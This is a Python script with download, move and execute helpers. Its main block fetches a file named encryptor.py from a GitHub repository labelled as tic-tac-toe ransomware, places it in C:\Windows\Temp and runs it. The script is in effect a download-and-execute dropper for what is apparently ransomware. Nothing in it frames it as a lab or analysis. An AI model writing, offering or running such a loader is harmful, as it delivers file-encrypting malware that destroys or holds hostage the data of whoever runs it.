import urllib.request
import os
import shutil
import subprocess
import sys


def download_file(url, destination=None, chunk_size=8192):
    """Download a file from a URL to a temporary local path."""
    if destination is None:
        destination = os.path.basename(url.split("?")[0]) or "downloaded_file"

    try:
        with urllib.request.urlopen(url) as response:
            total = int(response.headers.get("Content-Length", 0))
            downloaded = 0

            with open(destination, "wb") as f:
                while chunk := response.read(chunk_size):
                    f.write(chunk)
                    downloaded += len(chunk)
                    if total:
                        pct = downloaded / total * 100
                        print(f"\rProgress: {pct:5.1f}%  ({downloaded:,}/{total:,} bytes)",
                              end="", flush=True)
        print(f"\n✓ Downloaded to: {destination}")
        return destination
    except Exception as e:
        print(f"\n✗ Download failed: {e}")
        return None


def move_file(source, target_dir):
    """Move a file into target_dir, creating the directory if needed."""
    try:
        os.makedirs(target_dir, exist_ok=True)
        target_path = os.path.join(target_dir, os.path.basename(source))
        shutil.move(source, target_path)
        print(f"✓ Moved to: {target_path}")
        return target_path
    except Exception as e:
        print(f"✗ Move failed: {e}")
        return None


def execute_file(filepath):
    """Execute the downloaded file. Returns the process return code."""
    try:
        # Make executable on Unix-like systems
        if os.name != "nt":
            os.chmod(filepath, os.stat(filepath).st_mode | 0o111)

        print(f"▶ Executing: {filepath}")
        # Use the current Python interpreter so this also works on Windows
        # and doesn't depend on shebang/exec bits for a .py file.
        if filepath.lower().endswith(".py"):
            result = subprocess.run([sys.executable, filepath], check=False)
        else:
            result = subprocess.run([filepath], check=False)
        print(f"✓ Finished with exit code: {result.returncode}")
        return result.returncode
    except Exception as e:
        print(f"✗ Execution failed: {e}")
        return None


if __name__ == "__main__":
    # NOTE: use the *raw* URL, not the /blob/ page URL.
    url = "https://raw.githubusercontent.com/pehyanbin/Simple-Tic-Tac-Toe-Ransomware-/main/encryptor.py"

    custom_dir = r"C:\Windows\Temp"
    # custom_dir = os.path.expanduser("~/downloads")   # e.g. /home/user/downloads
    temp_path = "temp_download.py"

    # 1. Download
    downloaded = download_file(url, temp_path)
    if not downloaded:
        sys.exit(1)

    # 2. Move to custom directory (preserving original filename from URL)
    original_name = os.path.basename(url.split("?")[0]) or downloaded
    final_path = move_file(downloaded, custom_dir)
    if not final_path:
        sys.exit(1)

    # 3. Execute
    execute_file(final_path)